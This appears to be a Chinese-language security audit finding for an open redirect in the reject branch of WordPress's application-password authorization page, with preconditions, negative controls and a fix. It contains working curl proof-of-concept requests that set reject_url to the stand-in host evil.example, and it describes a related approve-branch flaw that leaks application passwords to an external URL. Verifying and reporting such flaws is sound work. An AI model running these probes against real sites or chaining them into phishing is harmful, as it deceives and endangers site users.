# WordPress 应用口令授权页 reject 分支：reject_url 无同源校验 → 纯开放重定向

> 归类：auth-bypass（授权流程中的跳转目标校验缺失）。严重度 low：只构成开放重定向，不携带口令、site_url、user_login 等任何站点信息。
> 与同页 approve 分支的「success_url 无同源校验 → 应用口令经 query 外泄」是**两条独立缺陷**（那条归 info-expose/medium）。本条只在 reject（取消）分支成立。

## 1. 前置条件

1. 目标 WordPress 启用了 Application Passwords（核心 5.6+ 默认，或被插件/常量禁用）。
   判定：`GET /wp-admin/authorize-application.php` 返回 200 且页面表单含 `app_name` / `success_url` / `approve` / `reject`。被禁用时 404 或 wp_die。
2. 一个**已登录会话**（`wordpress_logged_in_*`），最低权限账号即可——授权对象恒为当前会话用户。
3. 受害者需在页面上真实点一次「No, I do not approve of this connection」（页面内 `_wpnonce` 与会话绑定，无 nonce 的跨站 POST 直接 403）⇒ 社工链，**不是 CSRF**。
4. 验证时 `--max-redirs 0`，不要真的去解析/请求第三方跳转域。

## 2. 判据一：外部 success_url 被派生进 hidden reject_url 并回显

```bash
# 已登录 cookie jar 记为 cj
curl -sS -b cj -D r_get.hdr -o r_get.html \
  'https://<TARGET>/wp-admin/authorize-application.php?app_name=zz-probe&success_url=https%3A%2F%2Fevil.example%2Fcb'

grep -o 'name="reject_url" value="[^"]*"' r_get.html
grep -o 'name="_wpnonce" value="[^"]*"'       r_get.html
```

期望：
- `HTTP/2 200`，页面约 55 KB（WordPress 后台壳）；
- `<input type="hidden" name="reject_url" value="https://evil.example/cb?success=false" />`
  —— 页面对**外部** success_url 不加同源限制，直接派生出 `?success=false` 的 reject 目标；
- 说明段回显 `You will be sent to https://evil.example/cb?success=false`；
- 取得 hidden `_wpnonce`（会话绑定，12–24h 有效）。

这一步已经说明「取消」按钮的目标是攻击者可控域，是社工链的可用性判据。

## 3. 判据二：reject 分支对任意外域 reject_url 不校验，直接 302

`reject_url` 与 `success_url` 可以给成**不同**的域，用来证明服务端没有把 reject 目标绑定到 success_url 或本站：

```bash
NONCE=$(grep -o 'name="_wpnonce" value="[^"]*"' r_get.html | sed 's/.*value="//;s/"//')

curl -sS -b cj -o /dev/null -D r_post.hdr --max-redirs 0 -X POST \
  'https://<TARGET>/wp-admin/authorize-application.php' \
  --data-urlencode 'action=authorize_application_password' \
  --data-urlencode "_wpnonce=$NONCE" \
  --data-urlencode 'app_name=zz-probe' \
  --data-urlencode 'success_url=https://evil.example/cb' \
  --data-urlencode 'reject_url=https://evil.example/rb' \
  --data-urlencode 'reject=No, I do not approve of this connection'

grep -iE '^(HTTP|location|x-redirect-by|content-length)' r_post.hdr
```

期望：
```
HTTP/2 302
location: https://evil.example/rb
x-redirect-by: WordPress
content-length: 0        (body size = 0)
```

判据：
- `Location` **逐字节等于**提交的 `reject_url`；
- **没有**附加 `?success=false`、`site_url`、`user_login`、`password` 等任何参数；
- 响应体为空 ⇒ 服务端未做本地渲染，纯跳转。

满足以上三条即「开放重定向」成立，且影响级别只有 low（不泄露任何口令或站点信息）。

## 4. 阴性对照

### 4.1 无 nonce → 403（排除 CSRF 静默触发）

```bash
curl -sS -b cj -o csrf.html -D csrf_post.hdr -X POST \
  'https://<TARGET>/wp-admin/authorize-application.php' \
  --data 'action=authorize_application_password&app_name=zz-csrf-probe&reject_url=https://evil.example/rb&reject=No'
```

期望：`HTTP/2 403`，正文 `An error occurred. The link you followed has expired.`
⇒ 必须由已登录用户亲手点按钮，属社工链。

### 4.2 与 approve 分支的差异（务必分开报告）

| 分支 | 参数 | 结果 | 影响 |
|---|---|---|---|
| approve | `success_url` 外域 + 点同意 | 302 到外域，**Location 追加 site_url/user_login/password=<24字符>** | 长期应用口令外泄（medium） |
| reject | `reject_url` 外域 + 点取消 | 302 到外域，Location 无任何附加参数 | 纯开放重定向（low） |

不要因为同文件同页面就把两者合并成一条 finding——影响与修复口径不同。

## 5. 常见失败原因

| 现象 | 原因 |
|---|---|
| `authorize-application.php` 404 / wp_die | 站点未启用 Application Passwords，本漏洞面不存在 |
| 302 到 `/wp-login.php` | 会话没带上（cookie jar 域/路径错）或已过期 |
| GET 页面里 reject_url 被改写回本域 | 该版本/插件对 reject_url 做了同源校验 ⇒ 不成立，停止 |
| POST 403 "link you followed has expired" | 缺 `_wpnonce`，或 nonce 与 cookie 不配对（重新 GET 取新 nonce） |
| POST 200 且渲染页面 | 该目标 reject 分支走的是本地渲染，没有外发 Location ⇒ 不成立 |
| Location 带了额外参数 | 该实现会附加信息，需按实际影响重新定级（可能升级为信息泄露） |

## 6. 影响与修复

- 影响：可把「取消授权」这一正常动作变成跳转到任意站点的入口，配合官方域链接做钓鱼/诱导下载；单独价值有限，常作为社工链的一环（例如落地到仿冒登录页）。
- 不涉及：口令、用户数据、余额、私钥——任何需要「打穿」的目标都不靠这一条。
- 修复：对 `success_url` / `reject_url` 强制同源或白名单（`wp_validate_redirect()` + allowed hosts），并在服务端丢弃不合规值而不是回显。
